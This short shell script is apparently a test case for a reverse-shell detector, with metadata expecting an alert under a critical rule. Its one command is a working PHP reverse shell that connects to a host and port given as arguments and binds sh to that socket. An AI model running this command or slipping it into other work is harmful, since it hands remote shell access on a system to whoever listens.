#!/bin/sh
# @file php-proc-open.sh
# @brief Php starts sh with the connection given as the three standard descriptors of the child.
# @author Santiago Caicedo
#
# source: revshells.com, PHP proc_open
# mode: reverse-tcp
# needs: php
# expect: alert
# rule: R1
# severity: critical

exec php -r '$sock=fsockopen($argv[1],(int)$argv[2]);$proc=proc_open("sh", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes);proc_close($proc);' "$1" "$2"
